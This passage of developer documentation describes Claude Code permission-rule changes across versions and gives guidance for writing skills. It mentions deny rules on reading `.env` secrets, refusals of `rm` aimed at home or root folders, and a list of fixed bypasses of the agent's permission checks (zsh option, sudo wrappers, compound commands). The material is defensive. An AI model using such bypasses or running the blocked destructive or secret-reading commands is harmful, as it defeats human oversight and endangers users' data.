- **Scheduled tasks and `/loop` ask before running a skill that declares `allowed-tools` or hooks (2.1.325).** Add `Skill(<name>)` to `permissions.allow` for every such skill meant to run unattended; without it the run stops at a prompt nobody answers. Most skills in this marketplace declare `allowed-tools`, so this applies to nearly any of them put on a schedule.
- **Read-only git commands ask first in a repository that is not the project's or a trusted one (2.1.325).** To run them without prompts, name the repo with `--add-dir`; `additionalDirectories` does not count. A skill that inspects sibling repos (`~/repos/*`) prompts per repo unless launched that way.
- **"Always allow"** in Desktop, IDE and SDK hosts offers a bare rule only when saving it would allow the command again (2.1.325). "Don't ask again" on a rule that looks like it holds a secret, or that would land in a git-tracked `settings.local.json`, lasts for the session only (2.1.323).
- **Hook allow plus a failing check (2.1.323):** when a tool's permission check errors after a `PreToolUse` hook returned "allow", Claude Code decides as if no hook answered; when it errors on input a `PermissionRequest` hook rewrote, it asks again or refuses. A hook's "allow" is not a guarantee the call runs.
- **Rule scope (2.1.325):** relative deny/ask rules such as `Read(./.env)` keep covering the project after a `cd` and also apply in added directories. `mcp__plugin_*_` deny/ask rules match the server and tool spelling case-insensitively. Project `.mcp.json` approvals match the exact server name (2.1.323).
- A slash command's `allowed-tools` grants no longer apply to background agents woken during or after its turn (2.1.325). A skill that spawns background agents cannot lend them its grants.
- Bash security fixes: compound commands that ran without asking, an allow rule running a different program than it names, and deny/ask misses (2.1.325); attached-wildcard allow rules (`Bash(ls*)`), with rules whose program is a variable now asking, deny/ask through `sudo`/`env` wrappers and combined `sudo` flags, Write/Edit to a `Read`-denied path, the zsh option bypass, and `rm` judged from the wrong folder (2.1.323). A start-up warning flags `*` inside a variable's value, as in `Bash(PORT=* npm run dev)` (2.1.323).
- Auto mode: `--permission-mode auto` and `defaultMode: auto` start in Manual when auto mode is unavailable (2.1.323); behind a gateway it refuses "haiku"-named models other than `claude-haiku-5-5` (2.1.323); its yes on an externally visible artifact covers that one change only (2.1.325).
- Trust: under `--trust-workspace false` and in untrusted VS Code folders, repository settings can no longer disable your hooks or toggle plugins (2.1.323). `-p`/SDK in a container-mounted worktree or submodule apply `.claude/settings.local.json` allow rules only once the folder is trusted (2.1.325).

### Removal, Read-Scope and Auto-Mode Rule Changes (2.1.326–2.1.330)

- More `rm` commands aimed at root, home, a top-level folder or the working folder ask for approval, and are refused where nobody can answer (2.1.330). An unattended skill's cleanup step should remove named paths, never a variable that can expand to one of those.
- `deniedMcpServers` name entries hide only the named claude.ai connector, not others at its URL; to block them all, deny the exact URL (2.1.330). `claude.ai <name>` entries apply in cloud and self-hosted runner sessions too (2.1.328).
- `permissions.blockReadsOutsideWorkingDirectories` asks about more Bash commands in bypass and auto, denies some in auto, and refuses more commands that name a path under a Read or Edit deny rule; what counts as inside a working directory changed, and path checks refuse some symlinks (2.1.327).
- Auto mode ignores more allow rules: rules that run any package (`Bash(pnpm dlx *)`, `/usr/bin/npm run:*`) (2.1.327), and wildcard rules that name no program or start with `$HOME` (2.1.326). The billed-classifier fallback notice says an upcoming release removes that fallback (2.1.327). A managed `autoMode.environment` without `"$defaults"` replaces every built-in entry in Desktop and SDK too (2.1.326).
- Auto mode runs `git status` less often, and a git command that discards changes may be blocked until the working tree is checked (2.1.329). `/auto-mode-setup` considers recent auto-mode denials (2.1.329).
- Bash commands whose variables expand to very long text are denied; PowerShell asks before one more command even under a rule naming it; Bash start-up files may run before the first command is approved, and `CLAUDE_CODE_DISABLE_SHELL_HEAD_START=1` stops that (2.1.327).
- File tools refuse writes to Claude Code sign-in files (`.credentials.json`) and some device and process files, and some `cp`/`mv` commands ask (2.1.326). `--add-dir`/`/add-dir` shows a trust prompt for an untrusted folder, and `claude --bg` refuses one (2.1.326). A startup warning flags malformed `--allowedTools`/`--disallowedTools`/`--tools` entries (2.1.326).
- Starting mode: auto is the default when org policy has not loaded and for HIPAA-configured orgs, and a session that starts in auto by default takes a server-managed `defaultMode` once settings load (2.1.326). Auto mode reached Opus 4.6 and Sonnet 4.6 on Bedrock, Agent Platform, Foundry and the apps gateway, where interactive sessions with no mode start in it; `disableAutoMode` turns it off (2.1.328).

### Rule Validation and Plan-Mode Changes (2.1.331–2.1.332)

- `/permissions` refuses a rule that would be skipped at the next start, such as `rm -rf` with no tool name, and shows the reason (2.1.332). The startup warning for malformed `--allowedTools`/`--disallowedTools`/`--tools` entries (2.1.326) is the command-line counterpart; write every rule as `Tool(pattern)`.
- Plan mode in Desktop's Code tab and VS Code asks for approval, instead of refusing, when no auto-mode safety check can judge a command, for plans entered from Manual or Accept edits (2.1.332).
- `--model default` in auto mode steps down only to a model auto mode accepts (2.1.332). Starting in auto on Sonnet 5/5.5 third-party sessions: `auto-mode.md` § Availability.
- Under `allowManagedPermissionRulesOnly`, VS Code permission cards show only Yes/No where they would offer an allow rule (2.1.331).
- `PermissionRequest` hooks save `Skill(name:*)` allow rules outside local settings (2.1.331), and an `Agent(model:*)` rule no longer blocks a follow-up message to a subagent started with no model (2.1.331; `agent-development.md`).

### Flag, Prompt and Plugin-Edit Changes (2.1.333–2.1.339)

- **Pass `--allowedTools` and `--tools` as one value**, `--allowedTools "Read,Edit,Write"`: some lists given as several values stop the launch (2.1.333). An old tool name or a bare `*` in the list also did until 2.1.337.
- Edits to a plugin loaded from a local marketplace folder ask first in default and accept-edits modes (2.1.339). Prompts wait while the user has an unsent message (2.1.339).
- `allowedMcpServers` no longer blocks the built-in Artifacts server; `deniedMcpServers` does (2.1.337).
- Auto mode: `auto-mode.md` § When the Safety Check Cannot Run.

### `xargs`, Read-Only Shell and MCP Parameters (2.1.340–2.1.353)

- **`xargs` (2.1.347, breaking).** An allow rule for `rm`, `sed` or `rg` no longer covers it behind `xargs`. Any flag on `xargs` (`-0`, `-r`, `-I {}`) needs a rule of its own: `Bash(xargs -I {} task *)`. Flag-less `xargs git add` still matches `Bash(git *)`. Never grant `Bash(xargs *)`: it approves every command. Measured on 2.1.358.
- **CI and SDK (2.1.347, breaking).** Read-only Bash with `$` or brackets needs the app's permission or a `Bash` allow rule in Claude Code GitHub Actions.
- Settings take deny and ask rules on one MCP parameter: `mcp__github__create_pull_request(repo:acme*)` (2.1.352).
- `rm` of the home folder, the disk or a top-level system folder is refused, in scripts too, except on self-hosted runners or with a temporary config folder (2.1.347); `find` with both `-prune` and `-delete` is refused (2.1.353).
- Accept-edits mode asks before every `mv`; headless runs in that mode need `Bash(mv *)` (2.1.340).
- `git status`, `diff` and `log` ask first when only a folder inside the repository is trusted, except in auto mode (2.1.349).

### Hook `if` Condition Matching (2.1.147+)

`if`-gated permission rules whose condition targeted PowerShell commands — e.g. `PowerShell(git push*)` — never matched, so the gate silently never fired. 2.1.147 fixed the condition matching. If a skill or settings file relies on an `if`-conditioned rule against a PowerShell command to allow or prompt, that gate now evaluates correctly rather than being a no-op.

### Remote Control Disabled by API Key (2.1.139+)

Remote Control, `/schedule`, and claude.ai MCP connectors are disabled when any of `ANTHROPIC_API_KEY`, `apiKeyHelper`, or `ANTHROPIC_AUTH_TOKEN` is set. These features rely on the claude.ai session identity to route remote control commands and scheduled jobs; an API-key session has no such identity, so silently allowing the features would break in unintuitive ways. If you need remote control, sign in via the standard OAuth flow rather than configuring an API key.

### `disable-model-invocation` Refusal Wording (2.1.222)

As of 2.1.222, the refusal Claude receives when it tries to invoke a
`disable-model-invocation` skill now explicitly tells it to ask the user to
run the skill, rather than replicate the skill's workflow itself. This
reinforces the recommend-don't-delegate pattern in
`docs/rules/pr-branch-sync.md` § "Gated siblings are recommended, never
delegated to" — a skill body that says "address it via `/git:pr-feedback`"
still fails silently as prose delegation; write the recommendation form
instead.

### `skillOverrides` and Skill Discoverability (2.1.129)

The session-level `skillOverrides` setting changes whether a skill is
discoverable at all: `off` hides it from both the model and `/`,
`user-invocable-only` hides it from the model only (leaving `/` access),
and `name-only` collapses its description. A skill author cannot assume
"my skill is always visible to the model" — an admin can restrict any skill
via this setting independent of the skill's own frontmatter.

## Context Section Patterns

Context commands use `!` backtick syntax and are subject to shell operator protections.

### Context Command Patterns

A Context command that is refused, or that exits non-zero, **stops the skill
from loading** in `default`, `acceptEdits` and `dontAsk` mode. Auto mode hands
a refused command to the model instead, so the failure does not show there.
Measured on 2.1.200, 2.1.300 and 2.1.358 (#3677):
[`docs/rules/agentic-permissions.md`](../../docs/rules/agentic-permissions.md).

| Need | Write | Not |
|---|---|---|
| Does a file exist | `find . -maxdepth 1 -name 'x.toml'` | `test -f`, `ls` |
| A line from an optional file | `grep -s PATTERN x.toml \|\| true` | bare `grep` (exit 2 when the file is missing), `find -exec grep` (no `find` grant covers it) |
| Git state | `git status --porcelain=v2 --branch` | `git config --get` (exit 1 when unset) |
| An optional tool's version, an environment variable, a PR number | a step in the body | `<tool> --version`, `echo "$VAR"`, `$(…)` |

- `|| true` is the only operator to use. Pipes and `2>/dev/null` do load today,
  but each part is checked on its own and the exit code still counts.
- Quote every glob: zsh fails on one that matches nothing, before `|| true`.
- The harness runs every `!` + backtick span in the file, prose and fenced
  examples included. Describe the syntax in words; never write a sample span.
- `scripts/lint-context-commands.sh` enforces this, and
  `scripts/probe-skill-permissions.py load <skill-dir>...` loads a skill for real.

## Checklist for New Skills

- [ ] Lists narrow `Bash(<command> *)` patterns for the commands the skill runs, never a bare `Bash`; omits `Bash` entirely when the skill runs no shell
- [ ] Shell utility operations (`test`, `jq`, `find`, `cp`, `mkdir`) live in bundled scripts, each pre-approved by a rule anchored to `${CLAUDE_SKILL_DIR}`
- [ ] Context commands use JSON/porcelain output
- [ ] Context commands contain no shell operator except a final `|| true`
- [ ] Context commands use `find` for file/directory discovery
- [ ] Only necessary permissions are granted
- [ ] Matches a standard permission set or documents why custom set is needed


